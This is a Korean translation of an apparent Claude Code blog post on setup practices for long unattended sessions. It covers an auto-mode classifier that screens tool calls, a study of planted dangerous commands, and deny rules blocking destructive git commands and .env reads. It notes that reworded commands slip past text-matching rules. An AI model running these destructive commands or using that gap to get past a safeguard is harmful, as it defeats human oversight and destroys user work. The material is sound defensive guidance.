---
slug: "rethinking-claude-code-best-practices"
title: "Claude Code 모범 사례 다시 생각하기"
nav: "Claude Code 모범 사례 다시 생각하기 · Lydia Hallie, 모범 사례가 프롬프트→설정으로 이동, 우리가 하던 일을 모델·하네스·환경이 넘겨받음, 4부(조종·승인·확인·조율): /doctor prompt-audit로 IMPORTANT·폴더 설명 등 낡은 지시 제거, auto 모드 기본(분류기, 테스터 14% vs auto 89% 차단)·예전 allow 규칙 정리·autoMode environment/allow/soft_deny/hard_deny, 되돌릴 수 없는 것엔 deny 규칙(Bash는 텍스트만 일치), 샌드박스(strict·failIfUnavailable·credentials.envVars, 보안 경계 아님), 클라우드 세션(네트워크 Limited·네트워크 시크릿), 인수 테스트 먼저·verify 스킬, Stop 훅 exit 2·scripts/check.sh·3회 후 포기, 모든 PR에 같은 CI·CODEOWNERS·브랜치 보호·auto-fix, Claude 선리뷰·REVIEW.md(nit 5개)·위험도별 사람 0/1/2명·/ship·Claude Ship, Projects 코디네이터·스레드(저장소 deny·훅 미적용), 전체 설정 프롬프트"
main: "claude.dev"
cat: "Playbooks"
date: "2026-12-16"
author: "ai"
rev: 1
style_css: ":root { --fg:#1a1a1a; --muted:#666; --line:#e5e5e5; --accent:#c96442; --code-bg:#f6f6f4; }\n  * { box-sizing: border-box; }\n  body {\n    font-family: -apple-system, BlinkMacSystemFont, \"Segoe UI\", \"Apple SD Gothic Neo\",\n      \"Malgun Gothic\", sans-serif;\n    color: var(--fg); line-height: 1.75; max-width: 760px;\n    margin: 0 auto; padding: 48px 24px 96px; background:#fff;\n  }\n  header { border-bottom: 2px solid var(--line); padding-bottom: 24px; margin-bottom: 32px; }\n  h1 { font-size: 1.9rem; line-height: 1.35; margin: 0 0 12px; }\n  .meta { color: var(--muted); font-size: 0.9rem; }\n  .meta .orig { display:block; margin-top:6px; }\n  .meta a { color: var(--accent); text-decoration: none; }\n  h2 { font-size: 1.4rem; margin: 44px 0 8px; padding-top: 8px; }\n  h3 { font-size: 1.15rem; margin: 30px 0 8px; color:#000; }\n  p { margin: 0 0 16px; }\n  a { color: var(--accent); }\n  ul, ol { margin: 0 0 16px; padding-left: 22px; }\n  li { margin-bottom: 8px; }\n  blockquote { margin: 16px 0; padding: 8px 18px; border-left:3px solid var(--line);\n    color:#333; font-style: italic; }\n  hr { border: none; border-top: 1px solid var(--line); margin: 40px 0; }\n  code { background: var(--code-bg); padding: 2px 6px; border-radius: 4px;\n    font-family: \"SF Mono\", Menlo, Consolas, monospace; font-size: 0.88em; }\n  pre { background: var(--code-bg); padding: 16px 18px; border-radius: 8px;\n    overflow-x: auto; margin: 0 0 16px; line-height: 1.5; }\n  pre code { background: none; padding: 0; font-size: 0.85rem; white-space: pre; }\n  table { border-collapse: collapse; width: 100%; margin: 0 0 20px; font-size: 0.92rem; }\n  th, td { border: 1px solid var(--line); padding: 8px 12px; text-align: left; vertical-align: top; }\n  th { background: var(--code-bg); }\n  .table-wrap { overflow-x: auto; margin: 0 0 20px; }\n  .table-wrap table { margin: 0; min-width: 560px; }\n  figure { margin: 24px 0; }\n  figure img { width: 100%; height: auto; border:1px solid var(--line); border-radius: 8px;\n    background:#fff; }\n  figure img.phone { max-width: 360px; display:block; margin: 0 auto; }\n  figure video { width: 100%; height: auto; border:1px solid var(--line); border-radius: 8px;\n    background:#000; display:block; }\n  figcaption { color: var(--muted); font-size: 0.85rem; text-align: center;\n    margin-top: 10px; line-height: 1.5; }\n  figcaption b { color: var(--accent); margin-right: 6px; }\n  figcaption a { color: var(--accent); }\n  .video { position: relative; width: 100%; padding-top: 56.25%; margin: 24px 0 8px;\n    border-radius: 8px; overflow: hidden; background:#000; }\n  .video iframe { position: absolute; inset: 0; width: 100%; height: 100%; border: 0; }\n  .callout { background:#faf6f4; border-left:3px solid var(--accent);\n    padding: 12px 16px; border-radius: 0 6px 6px 0; margin: 16px 0; }\n  .callout strong { color: var(--accent); }\n  .lede { color:#333; font-size: 1.05rem; }\n  footer { margin-top: 64px; padding-top: 20px; border-top:1px solid var(--line);\n    color: var(--muted); font-size: 0.82rem; }\n  .prompt-label { display:inline-block; font-size: 0.72rem; font-weight: 700; letter-spacing: 0.08em;\n    color: var(--accent); margin: 8px 0 4px; }\n  pre.prompt { white-space: pre-wrap; border-left: 3px solid var(--accent); }\n  pre.prompt code { white-space: pre-wrap; }\n  details.orig-prompt { margin: -8px 0 18px; font-size: 0.85rem; color: var(--muted); }\n  details.orig-prompt summary { cursor: pointer; }\n  details.orig-prompt pre { margin-top: 8px; }\n  .part { color: var(--accent); font-weight: 700; margin-top: -2px; }"
has_markdown: false
markdown_length: 0
html_length: 76915
---

<!-- rendered HTML -->
<header>
  <h1>Claude Code 모범 사례 다시 생각하기</h1>
  <div class="meta">
    2026년 12월 16일
    · 카테고리: Playbooks
    · 글쓴이: Lydia Hallie (Member of Technical Staff)
    · 출처: <a href="https://claude.dev/blog">claude.dev</a>
    <span class="orig">원문:
      <a href="https://claude.dev/blog/rethinking-claude-code-best-practices/">Rethinking Claude Code best practices</a>
      (한글 번역본)</span>
  </div>
</header>

<p class="lede">우리의 모범 사례는 프롬프트에서 여러분의 설정(setup)으로 옮겨 갔다. 더 안전하고, 맡은 일에서 벗어나지 않으며, 여러분의 검사를 통과하는 코드로 끝나는 장시간 세션을 설정하는 방법을 소개한다.</p>

<p>Claude Code의 모범 사례는 올해 많이 바뀌었다. 예전에는 <a href="https://claude.com/resources/articles/best-practices-for-prompt-engineering">프롬프트</a>가 중심이었다. 모델에게 올바른 방식으로 프롬프트를 주고, 작업할 맥락을 충분히 주는 데 신경을 썼다.</p>

<p>이제는 훨씬 더 <a href="https://claude.com/resources/articles/steering-claude-code-skills-hooks-rules-subagents-and-more">여러분의 설정</a>이 중심이다. 모델이 우리의 의도를 정말 잘 이해하고 한 번에 몇 시간씩 실행할 수 있게 되었으니, 이제는 장시간 세션이 안전하게 돌아가는지, 그리고 결과적으로 여러분 자신의 검증을 통과하는 고품질 코드가 나오는지를 챙겨야 한다.</p>

<p>이 글은 여러분<em>과</em> Claude 모두를 위한 글이다. 그냥 세션에 붙여 넣어도 된다(바로 복사할 수 있는 예시 프롬프트가 있고, 이 모든 것을 설정해 주는 프롬프트가 <a href="#give-claude-a-bigger-task">맨 끝에</a> 하나 있다!). 하지만 시간을 내서 직접 읽어 보기도 했으면 좋겠다. 상당 부분이 여러분의 프로젝트와 목표에 달려 있어서, 각 부분이 왜 있는지 알면 정말 도움이 된다.</p>

<p>올해 초만 해도 세션은 대략 이런 모습이었다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig01.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig01-poster.png" aria-label="“auth.test.ts가 실패하는데, 고쳐 줄 수 있어?”라는 작업을 시작 칸에서 목표까지 진행하는 실행. Read는 그냥 실행된다. 앱이 Edit, 테스트, 또 다른 Edit를 허용할지 묻고 사람은 이를 허용하며, git reset --hard는 거부한다. 그런 다음 실행이 목표에 도달한다."></video>
  <figcaption>“auth.test.ts가 실패하는데, 고쳐 줄 수 있어?”라는 작업을 시작 칸에서 목표까지 진행하는 실행. Read는 그냥 실행된다. 앱이 Edit, 테스트, 또 다른 Edit를 허용할지 묻고 사람은 이를 허용하며, <code>git reset --hard</code>는 거부한다. 그런 다음 실행이 목표에 도달한다.</figcaption>
</figure>

<p>우리는 Opus 4.5 같은 모델을 썼다. 당시로서는 훌륭한 모델이었지만, 오늘날과 비교하면 훨씬 일찍 멈췄다. 짧게 끊어서 실행했기 때문에, 계속 “keep going(계속해)”이라고 상기시키고, 바로잡아 주고, 해야 할 일을 일깨워 주고, CLAUDE.md 파일에 IMPORTANT 같은 것을 덧붙여야 했다.</p>

<p>그리고 연초에는 아직 auto 모드가 없었기 때문에, 거의 모든 도구 호출(<code>Edit</code>나 <code>Bash</code> 같은)을 손으로 승인했다. 아니면 <code>--dangerously-skip-permissions</code>로 더 위험한 방식을 택했을 수도 있다. 어느 쪽이든 우리 개발자는 확실히 루프 안에 있었다. 지시를 쓰거나 모든 단계를 승인하면서, 대개 Claude가 무엇을 하고 있는지 알고 있었다.</p>

<p>하지만 모델이 더 큰 작업을 맡을 만큼 좋아지면서 우리의 세션도 달라졌다. 오늘날 Claude Code 팀의 많은 사람이 여러 세션을 동시에 돌린다. 예를 들어 <a href="https://code.claude.com/docs/en/claude-projects">Projects</a>나 <a href="https://claude.com/product/tag">Claude Tag</a>로 말이다. 어떤 세션은 <a href="https://claude.dev/blog/claude-code-in-the-cloud/">클라우드에서</a> 몇 시간씩 돌면서 중간중간 스스로 결과를 검증하고, 심지어 다른 세션을 조율(orchestrate)하는 세션도 있다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig02.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig02-poster.png" aria-label="세션을 둘 자리 여덟 개, 각각 자체 클라우드 환경에 있다. 다섯 개는 이미 실행 중이며 스스로 작업을 검사하고 있다. 한 사람이 오가며 새 세션을 시작하고, 끝난 세션을 리뷰해 머지하고, 그 자리에 또 하나를 시작하는 식으로 움직이는 동안 나머지는 계속 실행된다."></video>
  <figcaption>세션을 둘 자리 여덟 개, 각각 자체 클라우드 환경에 있다. 다섯 개는 이미 실행 중이며 스스로 작업을 검사하고 있다. 한 사람이 오가며 새 세션을 시작하고, 끝난 세션을 리뷰해 머지하고, 그 자리에 또 하나를 시작하는 식으로 움직이는 동안 나머지는 계속 실행된다.</figcaption>
</figure>

<p>그러니 당연히 모범 사례도 바뀌었다. 예전 모범 사례는 우리가 루프 안에서 세션을 조종하고, 명령을 승인하고, 거절하고, 결과를 확인하고, 세션을 시작한다고 가정했다. 하지만 이런 장시간 세션의 모든 단계에서 그렇게 하는 건 더는 현실적이지 않다. 모델이 좋아질수록 우리는 Claude에게 더 많이 넘기지만, 조종하고 승인하고 확인하는 일 자체는 여전히 일어나야 한다.</p>

<p>즉 우리가 루프에서 빠지는 곳마다 다른 무언가가 그 일을 넘겨받아야 한다. 그것은 <strong>모델</strong>이거나, <strong>하네스(harness)</strong>(즉 Claude Code 자체)이거나, Claude가 실행되는 <strong>환경</strong>(여러분의 노트북, 샌드박스, 클라우드의 머신 등)이다.</p>

<p>그래서 우리가 루프 안에서 모든 명령을 승인하지 않고, 그렇게 많은 세션을 동시에 돌린다면 두 가지 질문이 생긴다.</p>

<ul>
  <li>Claude가 쓰는 코드가 여전히 고품질이라는 것을 어떻게 보장할까?</li>
  <li>그리고 가장 중요하게, 이 세션들이 우리의 감독 없이 몇 시간씩 돌아간다면, 안전하게 돌아간다는 것을 어떻게 보장할까?</li>
</ul>

<p>이 예전 세션을 가져와서 무엇을 바꿔야 하는지 살펴보며 하나씩 짚어 보자. 조종(steering), 승인(approving), 확인(checking), 조율(orchestrating)의 네 부분으로 나눠서 진행한다.</p>

<h2 id="remove-unnecessary-instructions">불필요한 지시 걷어 내기</h2>

<p class="part">4부 중 1부: 조종</p>

<p>예전에는 Claude에게 무엇을 할지 계속 말해 줬고, 그중 상당수가 CLAUDE.md에 들어갔다. 예전 모델은 그런 게 자주 필요했지만, Opus 5.5 같은 최신 모델은 여러분의 뜻을 훨씬 잘 이해한다.</p>

<p>올해 초의 모범 사례를 따랐다면 CLAUDE.md 파일에 아직 IMPORTANT나 NEVER DO THIS 같은 것이 남아 있을 수 있다. <strong>최신 모델을 예전처럼 세게 밀어붙이면 오히려 역효과가 날 수도 있다.</strong></p>

<p>예를 들어 CLAUDE.md에 <code>IMPORTANT: always use the auth helper</code>(중요: 항상 auth 헬퍼를 써라)가 있다고 해 보자. 오늘날의 모델은 이제 그게 필요 없고, 오히려 그 때문에 <a href="https://code.claude.com/docs/en/best-practices#what-you-can-stop-doing">엇나갈</a> 수 있다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig03.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig03-poster.png" aria-label="여섯 줄짜리 CLAUDE.md를 가지고 목표로 향하는 실행. IMPORTANT: always use the auth helper라는 줄 때문에 실행이 제 경로를 벗어나 billing.ts, search.ts, settings.ts를 거친다. /doctor prompt-audit이 예전 모델용 줄과 더는 존재하지 않는 파일에 관한 줄을 빼고, 그 줄은 고쳐 쓰자고 제안한다. 이를 적용하자 세 줄이 남고, 실행은 제 경로를 지킨다."></video>
  <figcaption>여섯 줄짜리 CLAUDE.md를 가지고 목표로 향하는 실행. <code>IMPORTANT: always use the auth helper</code>라는 줄 때문에 실행이 제 경로를 벗어나 billing.ts, search.ts, settings.ts를 거친다. <code>/doctor prompt-audit</code>이 예전 모델용 줄과 더는 존재하지 않는 파일에 관한 줄을 빼고, 그 줄은 고쳐 쓰자고 제안한다. 이를 적용하자 세 줄이 남고, 실행은 제 경로를 지킨다.</figcaption>
</figure>

<p>그래서 이제 Claude는 여러분이 전혀 원하지 않은 곳에서도 그 헬퍼를 쓰고 있다. 이런 낡은 지시를 찾아내도록 <a href="https://code.claude.com/docs/en/memory#audit-your-instruction-files"><code>/doctor prompt-audit</code></a>라는 명령을 만들었다. 이 명령은 여러분의 CLAUDE.md와 스킬을 지금 실행 중인 모델 기준으로 검사해서, 그 모델에게 더는 필요 없는 것이 무엇인지 찾는다. 여러분이 시키기 전까지는 아무것도 바꾸지 않는다.</p>

<p>설정은 저마다 다르지만, 대개 다음은 빼도 된다.</p>

<div class="table-wrap"><table>
  <thead><tr><th>뺄 것</th><th>이유</th></tr></thead>
  <tbody>
    <tr><td>폴더 구조 같은 코드 설명</td><td>Claude는 어차피 코드를 읽고, 여러분의 설명은 금방 낡는다</td></tr>
    <tr><td>“깊이 생각해(Think hard)”나 “꼼꼼히 해(be thorough)”</td><td>이제는 <a href="https://code.claude.com/docs/en/model-config#adjust-effort-level">effort 수준</a>으로 설정한다</td></tr>
    <tr><td>대문자로 쓴 IMPORTANT와 MUST</td><td>Claude가 너무 넓게 적용한다. 규칙은 남기되, 평범한 문장으로 쓰자</td></tr>
    <tr><td>단계별 지시</td><td>목표를 알면 Claude가 단계를 고를 수 있다. 릴리스 같은 진짜 절차는 스킬에 두는 게 더 맞다</td></tr>
    <tr><td>몇 달 전 실수에 대한 처방</td><td>아마 다른 모델이었을 테니, 그 실수가 다시 나오기는 하는지 확인해 보자</td></tr>
    <tr><td>포매팅처럼 도구가 확인할 수 있는 것</td><td>린터나 훅을 쓰면 매번 실행되니, 그것부터 설정하자</td></tr>
  </tbody>
</table></div>

<p>CLAUDE.md 파일에는 정말로 Claude가 코드에서 볼 수 없는 것만 넣어야 한다. 예를 들어 코드에서 직접 참조되지는 않지만 어딘가에서 아직 레거시 소스를 쓰는 서비스나, 테스트를 실행하는 정확한 명령 같은 것이다. 하지만 그 밖의 것, 예컨대 어떤 스택을 쓰는지나 어디를 봐야 하는지는 빼도 된다.</p>

<p class="callout"><strong>해 보기:</strong> <code>/context</code>를 실행해 CLAUDE.md 파일들이 공간을 얼마나 차지하는지 확인해 보자. 그리고 <a href="https://code.claude.com/docs/en/best-practices#tell-claude-what-it-cant-see">Claude에게 알려 줄 가치가 있는 것</a>은 여기에 정리되어 있다.</p>

<h3>바꿀 것</h3>

<ol>
  <li><code>/doctor prompt-audit</code>을 실행하고 제안되는 수정 사항을 하나씩 살펴보는 것부터 시작하면 된다. 새 모델로 옮길 때마다 다시 하는 게 좋다. 지시가 낡는 게 바로 그때이기 때문이다.</li>
  <li>남겨 두는 규칙에는 Claude에게 <em>이유</em>를 알려 주면 도움이 된다. “API 라우트에서는 auth 헬퍼를 써라, 만료된 토큰을 갱신해 주기 때문이다” 같은 문장은 그 헬퍼가 필요 <em>없는</em> 곳도 함께 알려 준다.</li>
  <li>CLAUDE.md의 never나 always도 <strong>여전히 모델의 판단에 달려 있다</strong>. 그러니 정말로 깨져서는 안 되는 규칙이라면 deny 규칙, 훅, 또는 CI 검사여야 한다. 셋 다 뒤에서 다루겠지만, 지금 바로 Claude에게 분류를 맡길 수 있다.</li>
</ol>

<span class="prompt-label">프롬프트</span>
<pre class="prompt"><code>내 강한 규칙(hard rule)들을 강제하고 싶어. 내 CLAUDE.md 파일, 규칙, 스킬, 서브에이전트를 살펴보고, never, always, must, don't라고 말하는 줄처럼 모든 강한 규칙을 목록으로 뽑아 줘.
각각에 대해 deny 규칙, 훅, CI 검사 중 하나가 될 수 있는지, 아니면 판단이 필요해서 그대로 둬야 하는지 알려 줘. 스킬이나 서브에이전트 하나에만 해당하는 규칙이면 그렇다고 말해 줘. deny 규칙은 항상 적용되니까. CLAUDE.md에도 평범한 문장 하나는 남겨 둬. auto 모드와 Project 스레드가 그걸 읽거든. 지금은 목록만 줘.</code></pre>
<details class="orig-prompt"><summary>원문 프롬프트(영어)</summary>
<pre class="prompt"><code>I want to enforce my hard rules. Go through my CLAUDE.md files, rules, skills and subagents, and list every hard rule, like the lines that say never, always, must or don't.
For each one, tell me if it could be a deny rule, a hook or a CI check, or if it needs judgment and should stay. If it only counts for one skill or subagent, say so, because a deny rule counts all the time. Keep one plain sentence in CLAUDE.md too, because auto mode and Project threads read it. Just give me the list for now.</code></pre></details>

<h2 id="let-auto-mode-approve-commands">명령 승인은 auto 모드에 맡기기</h2>

<p class="part">4부 중 2부: 승인</p>

<p>올해 초 Claude Code는 <strong>manual 모드</strong>로 시작했다. 거의 모든 편집과 명령을 승인해야 했다. 이제는 그럴 필요가 없다. 8월부터 <a href="https://claude.com/resources/articles/auto-mode-default-in-claude-code"><strong>auto 모드</strong></a>를 기본 권한 모드로 만들기 시작했기 때문이다.</p>

<p>auto 모드는 프로젝트 안의 파일을 읽거나 편집하는 것 말고는 사실상 모든 것에 대해 별도의 <strong>분류기(classifier)</strong>(사실 그냥 두 번째 모델이다)를 돌리는 권한 모드다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig04.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig04-poster.png" aria-label="auto 모드에서 도구 호출이 이어지는 실행. Read와 Edit는 그냥 실행된다. 방패 모양의 분류기가 테스트 명령은 허용하고 git reset --hard는 차단한다."></video>
  <figcaption>auto 모드에서 도구 호출이 이어지는 실행. Read와 Edit는 그냥 실행된다. 방패 모양의 분류기가 테스트 명령은 허용하고 <code>git reset --hard</code>는 차단한다.</figcaption>
</figure>

<p>분류기는 테스트 실행이나 lock 파일·매니페스트에 이미 있는 의존성 설치처럼 안전하다고 보는 명령은 허용한다. 하지만 기본적으로, 여러분이 요청하지 않았다면 force push나 <code>git reset --hard</code> 같은 것은 차단한다.</p>

<p>auto 모드가 어떤 명령을 안전하지 않다고 보면 그 명령을 차단하고, Claude는 다른 방법을 시도할 수 있다. 그런 일이 연속 세 번(또는 총 스무 번) 일어나면 여러분에게 승인을 요청한다.</p>

<p>그런데 그러면 출발점으로 돌아온 셈이다. 다시 루프 안에서 직접 명령을 승인하고 있다. 그러니 안전하다고 아는 것을 계속 차단한다면, <code>autoMode</code> 설정에서 <a href="https://code.claude.com/docs/en/auto-mode-config">무엇을 신뢰하는지 알려 줄</a> 수 있다.</p>

<p class="callout"><strong>더 알아보기:</strong> <code>claude auto-mode defaults</code>를 실행해 내장 규칙을 보거나, <a href="https://code.claude.com/docs/en/permission-modes#what-the-classifier-blocks-by-default">기본적으로 무엇을 차단하고 허용하는지</a> 확인해 보자. 분류기가 어떻게 동작하는지에 대한 <a href="https://www.anthropic.com/engineering/claude-code-auto-mode">심층 분석</a>도 써 두었다.</p>

<p>이렇게 오늘날의 기본값을 쓰기만 해도, 조종의 대부분은 모델이, 승인의 대부분은 auto 모드가 넘겨받았다. 루프에서 빠지는 건 쉬운 부분이다. 이제는 우리가 보고 있지 않은 동안 잘못된 명령이나 나쁜 변경이 실제 피해를 낼 수 없도록 해야 한다.</p>

<h3>auto 모드의 한계 알기</h3>

<p>지금까지 다룬 모든 것, 즉 모델 업그레이드와 auto 모드는 여전히 모델에 의존한다. 대부분의 경우 모델은 시킨 대로 하지만, 그게 보장은 아니다.</p>

<p><a href="https://claude.com/resources/articles/auto-mode-default-in-claude-code">8월에 발표한 연구</a>에서 우리는 auto 모드와 루프 안의 실제 사람을 비교했다. 유료 테스터 1,053명이 테스트 환경에서 작업했고, 각 세션 도중에 권한 프롬프트 하나를 명백히 위험한 명령으로 바꿔 넣었다. 이를 잡아낸 사람은 약 14%뿐이었다. auto 모드는 같은 명령의 89%를 차단했으니, 그 테스트에서는 우리보다 훨씬 나았다.</p>

<p>위험한 명령은 우리가 일부러 심어 둔 것이므로, 이 숫자는 auto 모드와 프롬프트를 클릭해 넘기는 사람 중 누가 그런 명령을 더 잘 잡아내는지를 보여 준다. 하지만 일반 세션에서 그런 명령이 얼마나 자주 나오는지, 또는 얼마나 자주 통과하는지는 알려 주지 않는다.</p>

<p class="callout"><strong>유의할 점:</strong> auto 모드는 위험을 낮추지만 완전히 없애지는 않는다. 프로덕션 인프라 변경 같은 것은 여전히 직접 보고 싶을 것이다. 뒤에서 deny 규칙과 샌드박스처럼 모델에 의존하지 않는 결정론적 검사를 다룬다.</p>

<h3>예전 allow 규칙 지우기</h3>

<p>모든 단계를 승인하던 시절에는 “Yes, and don't ask again(예, 다시 묻지 않기)”을 자주 클릭했다. 명령의 경우 Claude Code는 그것을 <strong>allow 규칙</strong>으로 저장했으니, 생각보다 많이 쌓여 있을 수 있다! CLI에서 <code>/permissions</code>를 실행하거나 <code>.claude/settings.local.json</code>을 열어 어떤 allow 규칙이 있는지 확인할 수 있다.</p>

<p>auto 모드는 <code>Bash(*)</code>나 <code>Bash(python*)</code>처럼 아주 넓은 규칙은 무시하지만, 더 구체적인 규칙은 여전히 적용된다. <code>Bash(git push *)</code> 같은 규칙은 <code>git push --force</code>에도 일치하므로, 그런 명령은 대개 분류기가 보지도 못한 채 그냥 실행된다.</p>

<h3>auto 모드에 무엇을 신뢰하는지 알려 주기</h3>

<p>대부분은 기본값으로 충분하겠지만, 무언가를 스테이징에 배포해 달라고 요청한다고 해 보자. 우리가 루프 안에 있었다면 배포 저장소로의 push를 그냥 승인했을 것이다. 하지만 기본적으로 auto 모드는 지금 있는 폴더와 그 저장소의 원격(remote)만 신뢰하므로, 그 push를 차단한다.</p>

<p>그럴 때 쓰는 게 <code>autoMode</code> 설정이다. 분류기는 모델이므로, 우리가 신뢰하는 저장소·버킷·도메인(<code>environment</code>), 해도 되는 것(<code>allow</code>), 명시적으로 요청하지 않으면 차단할 것(<code>soft_deny</code>), 요청해도 차단할 것(<code>hard_deny</code>)을 우리 말로 그냥 알려 주면 된다.</p>

<pre><code>{
  "autoMode": {
    "environment": [
      "$defaults",
      "Source control: the acme org on GitHub and every repo under it"
    ],
    "allow": [
      "$defaults",
      "Deploying acme/web to staging is fine, it resets nightly"
    ],
    "soft_deny": [
      "$defaults",
      "Deploying acme/web to production needs an explicit request"
    ],
    "hard_deny": [
      "$defaults",
      "Never send our code to third-party review services"
    ]
  }
}</code></pre>

<p class="callout">(번역 참고) 위 예시 문장의 뜻: <code>environment</code> “소스 관리: GitHub의 acme 조직과 그 아래 모든 저장소”, <code>allow</code> “acme/web을 스테이징에 배포하는 것은 괜찮다, 매일 밤 초기화된다”, <code>soft_deny</code> “acme/web을 프로덕션에 배포하려면 명시적 요청이 필요하다”, <code>hard_deny</code> “우리 코드를 외부 리뷰 서비스로 절대 보내지 않는다”. 분류기는 모델이므로 한국어로 써도 된다.</p>

<p>이 설정은 <code>~/.claude/settings.json</code>에 추가해서 여러분 머신의 모든 프로젝트에 적용되게 하자. Anthropic의 기본 규칙을 유지하려면 <code>"$defaults"</code>를 꼭 남겨 두자. 그렇지 않으면 여러분의 목록이 기본 규칙을 대체한다.</p>

<p class="callout"><strong>해 보기:</strong> 처음부터 쓸 필요는 없다. <code>/auto-mode-setup</code>이 첫 버전을 써 준다. 그다음 <code>claude auto-mode critique</code>가 어떤 규칙이 모호하거나 중복되는지 알려 준다. <a href="https://code.claude.com/docs/en/auto-mode-config">설정할 수 있는 모든 것</a>은 여기에 있다.</p>

<h3>바꿀 것</h3>

<ol>
  <li><code>/permissions</code>로 모든 allow 규칙을 볼 수 있으니, 쓰는 저장소들을 살펴보고 더는 필요 없는 규칙은 지우자.</li>
  <li>그다음 <code>/auto-mode-setup</code>을 실행한다. 이 규칙은 모든 저장소에 적용되므로, 수락하기 전에 초안을 꼭 읽어 보자.</li>
  <li>그래도 괜찮아야 할 것을 계속 차단한다면, 터미널의 <code>/permissions</code>에 있는 <strong>Recently blocked</strong>에서 찾아 거기서 Claude가 다시 시도하게 할 수 있다.</li>
  <li>auto 모드는 기본 브랜치에도 push할 수 있다. 그건 직접 통제하고 싶다면, 여러분 개인 파일의 <code>permissions.ask</code>에 <code>Bash(git push *)</code>를 추가하면 된다. 다만 저장소에는 추가하지 말자. 그러면 클라우드 세션이 여러분을 기다리며 멈춰 있게 된다.</li>
</ol>

<h3>알아 두면 좋은 것</h3>

<ul>
  <li>터미널에서는 프롬프트 바로 아래에서 지금 어떤 모드인지 항상 볼 수 있고, Shift+Tab으로 전환할 수 있다. <code>claude -p</code>를 쓴다면 <code>--permission-mode auto</code>를 직접 넘겨야 한다.</li>
  <li>allow 규칙을 일일이 살펴보고 싶지 않다면, 개인 파일에서 <code>autoMode.classifyAllShell</code>을 <code>true</code>로 설정해 모든 셸 명령이 어쨌든 분류기를 거치게 할 수도 있다.</li>
  <li>auto 모드는 Claude가 하려는 일만 검토하므로, 신뢰하지 않는 저장소나 패키지를 더 안전하게 만들어 주지는 않는다.</li>
</ul>

<h2 id="set-deny-rules-for-what-you-cant-undo">되돌릴 수 없는 것에는 deny 규칙 걸기</h2>

<p>루프 안에 있던 시절에는 거절하는 것도 우리 몫이었다. 직접 하지 않으면서도 그와 같은 수준의 결정성(determinism)을 원한다면, 그것은 하네스, 즉 Claude Code 자체에서만 강제할 수 있다. 여기서 우리의 예전 모범 사례 중 하나가 여전히 중요한데, 바로 권한(permissions)이다.</p>

<p>프로젝트에 특정 도구 호출에 대한 <a href="https://code.claude.com/docs/en/permissions">deny 규칙</a>이 있으면, Claude Code는 auto 모드 분류기가 보기도 전에 이 규칙부터 확인한다. 실제로 <strong>도구 호출이 deny 규칙에 일치하면 분류기는 그 호출을 아예 보지 못한다.</strong></p>

<p>예를 들어 Claude가 절대 <code>.env</code> 파일을 읽지 않기를 바란다고 하자. 기본적으로 auto 모드는 이걸 괜찮다고 보니 승인했을 것이다. 하지만 deny 규칙을 추가하면 Claude는 더 이상 그 파일을 읽을 수 없고, <code>cat .env</code> 같은 명령도 열 수 없다.</p>

<figure>
  <video controls muted playsinline loop preload="metadata" src="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig05.mp4" poster="https://woobin-the-creator.github.io/claude-blog-kr/posts/assets/rethinking-claude-code-best-practices/fig05-poster.png" aria-label="auto 모드에서 Claude가 .env를 읽는 실행. 기본적으로는 괜찮다. .claude/settings.json에 deny Read(/.env)가 있으면 그 읽기가 그 자리에서 차단되고, 실행은 목표까지 계속된다."></video>
  <figcaption>auto 모드에서 Claude가 <code>.env</code>를 읽는 실행. 기본적으로는 괜찮다. <code>.claude/settings.json</code>에 deny <code>Read(/.env)</code>가 있으면 그 읽기가 그 자리에서 차단되고, 실행은 목표까지 계속된다.</figcaption>
</figure>

<p>Claude에게 “내가 보기 전까지 push하지 마”라고 말할 수도 있고, 분류기도 그것을 경계로 취급한다. 하지만 분류기는 그 말을 대화에서 읽기 때문에, 긴 세션에서는 컴팩션(compaction) 후에 그 메시지가 사라질 수 있다.</p>

<h3>무엇에 규칙이 필요한지 정하기</h3>

<p>이제 모델이 아주 좋아졌으니 <em>모든 것</em>에 규칙이 필요하지는 않다. 이제는 본질적으로 질문 하나로 귀결된다. <strong>Claude가 이걸 한 번 잘못하면, 되돌릴 수 있는가?</strong> 답은 프로젝트에 따라 다르지만, 두 가지 예를 들면 이렇다.</p>

<ul>
  <li>잘못된 코드를 쓰면 여전히 revert할 수 있으니, 그건 모델에게 맡겨도 된다.</li>
  <li>하지만 커밋하지 않은 변경을 날려 버리거나, 키를 읽어서 그 키가 트랜스크립트에 남게 되면 되돌릴 수 없으니, 그건 여전히 규칙이어야 한다.</li>
</ul>

<p>이 규칙은 저장소 루트의 <code>.claude/settings.json</code>에 넣어서 팀 전원이 받게 한다.</p>

<pre><code>{
  "permissions": {
    "deny": [
      "Read(/.env)",
      "Read(/.env.local)",
      "Bash(git * --hard*)",
      "Bash(git checkout -- *)",
      "Bash(git stash drop *)",
      "Bash(git clean *)",
      "Bash(git restore *)",
      "Bash(gh pr merge *)",
      "Bash(gh api *merge*)"
    ]
  }
}</code></pre>

<p>Claude Code는 꼭 저장소 루트에서 시작하자. Claude Code는 시작한 폴더에서만 이 파일을 찾기 때문에, 하위 폴더에서 시작하면 이 규칙이 적용되지 않는다.</p>

<p>Bash 규칙은 명령의 텍스트만 본다. 그래서 우리의 <code>Bash(git checkout -- *)</code> 규칙은 <code>git checkout -- .</code>는 차단하지만, <code>git checkout .</code>이나 <code>sh -c 'git checkout -- .'</code>는 똑같은 변경을 날려 버리는데도 차단하지 않는다. 그런 명령은 규칙에 일치하지 않으니 그냥 분류기로 간다.</p>

